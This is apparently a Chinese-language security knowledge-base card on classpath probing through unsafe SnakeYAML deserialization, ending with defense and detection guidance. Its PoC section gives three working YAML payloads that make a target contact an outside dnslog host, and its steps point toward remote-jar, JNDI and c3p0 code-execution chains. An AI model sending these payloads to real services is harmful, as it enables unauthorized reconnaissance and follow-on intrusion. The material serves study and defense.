---
id: web-java-deser-snakeyaml-class-probing-dns-oob
title: SnakeYAML 默认 Constructor 类探测：URLClassLoader 触发 SPI 请求、URL 作 Map key 触发 hashCode DNS、实例化待测类据报错判存在
type: scenario
domain: web
path: web/java/deserialization
technique: snakeyaml-class-probing-dns-oob
aliases:
- SnakeYAML 类探测
- YAML 探测 classpath
- 反序列化类存在性探测
- URL key hashCode 探测
- ScriptEngineManager 探测
tags:
- java
- snakeyaml
- deserialization
- probing
- dnslog
- urldns
- urlclassloader
- classpath
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:26:14+08:00'
  notes: 已对照原文与全部22图核对：01图 setter 观察（构造→setName/setAge/setTest、public passwd 不触发 setPasswd）；02-08图 load→loadFromReader→getSingleData→constructDocument→constructObject→constructMapping/createEmptyJavaBean→PropertyUtils 公共字段，与原文解析流程一致；09-14图 ScriptEngineManager(URLClassLoader) initEngines→ServiceLoader→URL 为 http://127.0.0.1:9000/yaml-payload.jar→LazyIterator.nextService 加载 NashornScriptEngineFactory→AwesomeScriptEngineFactory 实例化，证实 URLClassLoader+SPI 探测机制。未验证点：三种探测 payload 原文均无 dnslog 回显截图（URL key hashCode 属 URLDNS 等价已知原语；类存在性探测为原文断言），未本机复跑；原文未标注 SnakeYAML 受影响版本，affected_versions 留空；frontmatter 无 sources/source_url。dedup top1 为自身，其余候选（nGrinder/TarzanCMS/Nacos 产品卡、URLDNS 卡、JEXL gadget 卡）非同链；dup-scan 无涉及本卡 pair。
---

## 一句话结论

当应用使用 SnakeYAML 默认 Constructor 解析不可信 YAML 且目标可出网/DNS 可达时，可用 `!!` 标签在解析期构造对象并借副作用探测 classpath：`ScriptEngineManager` 包 `URLClassLoader` 触发 SPI 文件请求、`URL` 作 Map key 触发 `hashCode` 的 DNS 解析、以及把待测类放在 Map 中先实例化（`{}` 无参 / `[]` 带参构造）再以是否报错判断类与构造器是否存在。

## 原理

- SnakeYAML 默认 Constructor 支持 `!!类名` 全局标签：`[args]` 表示按参数调用构造器，`{k: v}` 表示无参构造后按 JavaBean setter 赋值。解析（`Yaml.load`）即执行这些构造与赋值，无需后续业务调用。
- **URLClassLoader 探测**：`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://dnslog/"]]]]` 会以攻击者提供的 URLClassLoader 实例化 `ScriptEngineManager`；其构造器 → `init` → `initEngines` 用 `ServiceLoader<ScriptEngineFactory>` 在该 ClassLoader 中查找 `META-INF/services/javax.script.ScriptEngineFactory`，从而向 `http://dnslog/` 发起请求。DNS/HTTP 平台收到请求即证明 `ScriptEngineManager`/`URLClassLoader`/`URL` 均可用、SPI 解析路径可达（也直接对应 yaml-payload RCE 的前置条件）。
- **URL 作 Map key 探测**：`{!!java.net.URL ["http://dnslog/"]: 1}` 在 SnakeYAML 构建 Map 时对 key 计算 `hashCode`，`URL.hashCode()` 触发域名解析——与 URLDNS 链同一原理，但入口换成 YAML map 构造，解析期即产生 DNS 记录。
- **内部类存在性探测**：`{!!java.util.Map {}: 0, !!java.net.URL ["http://dnslog/"]: 1}` 先在 map 中实例化待测类，再放入 URL key；若整体解析不报错且收到 DNS，说明待测类存在且可实例化。`{}` 代表无参构造，`[]` 代表按参数构造（如复制构造），构造器不匹配会抛异常，可据此区分「类不存在」与「构造器不匹配」。
- 三种探测都不要求命令执行能力，只验证类/构造器存在性与出网，是后续选链（SPI 远程 jar、JNDI gadget、二次反序列化）的先决侦察。

## 触发条件

- 应用把不可信 YAML 交给 `new Yaml().load()` 等默认 Constructor 入口，未使用 `SafeConstructor`/类型白名单。
- 目标可访问攻击者 DNS/HTTP（OOB 观测）；无出网时只能靠报错/回显差异做盲判断。
- 待测类与依赖位于目标 classpath。

## 利用步骤

1. 先确认默认 Constructor 可用：提交 `!!java.lang.String abc` 一类无害标签，观察是否正常解析。
2. 出网探测：提交 URLClassLoader+ScriptEngineManager payload，观察 DNS/HTTP 平台是否收到请求。
3. 若上一步无请求，改用 URL map key payload；两者可区分「类加载器受控」与「仅 map 构建可触发 hashCode」。
4. 类存在性判断：把待测类放进 map（`{}` 无参或 `[]` 带参），与 URL key 组合提交；解析成功=DNS 命中=类存在且构造匹配，异常则读报错信息区分原因。
5. 探测结果用于选链：SPI 可用则准备 META-INF/services jar；某 JNDI gadget 类存在则换对应 setter payload；存在 c3p0 则评估 HexAsciiSerializedMap 二次反序列化。

## PoC

```yaml
# 1) URLClassLoader 探测（ScriptEngineManager 构造期 SPI 扫描发起请求）
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://tcbua9.ceye.io/"]]]]
```

```yaml
# 2) URL 作 Map key，hashCode 触发 DNS
{!!java.net.URL ["http://tcbua9.ceye.io/"]: 1}
```

```yaml
# 3) 内部类存在性探测（先实例化待测类再放 URL key；{} 无参构造，[] 按参数构造）
{!!java.util.Map {}: 0, !!java.net.URL ["http://tcbua9.ceye.io/"]: 1}
```

```text
# 预期：DNS/HTTP 平台收到解析请求；类不存在或构造器不匹配时解析报错
```

## 变体与关联

- 变体：`!<tag:yaml.org,2002:类名>` 全写标签与 `%TAG` 声明可在 `!!` 被过滤时使用，见 [[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]（全写标签绕过）。
- 变体：探测成立后直接转利用：ScriptEngineManager SPI 远程 jar（见产品案例卡）、JNDI setter gadget（见 [[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]）、c3p0 二次反序列化。
- 关联：[[web-java-deser-jdk-urldns-dns-probe]]（URLDNS 探测反序列化入口）、[[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]、[[web-java-deser-ngrinder-github-validate-snakeyaml]]。
- 边界：`SafeConstructor`/类型白名单、完全无出网且无错误回显时探测失效。

## 检测与防御

- 防御：用 `SafeConstructor` 或显式类型白名单解析不可信 YAML；不允许默认 Constructor 加载任意类。
- 防御：限制服务出站 DNS/HTTP，降低 OOB 探测可用性。
- 检测：YAML 输入中出现 `!!`/`!<tag:yaml.org,2002:` 后跟 `java.net.URL`、`URLClassLoader`、`ScriptEngineManager`、`java.util.Map` 等类名；解析期异常堆栈中出现 `ScriptEngineManager.initEngines`、`URL.hashCode`、`ServiceLoader` 等调用；DNS/HTTP 日志中出现解析期异常外连。
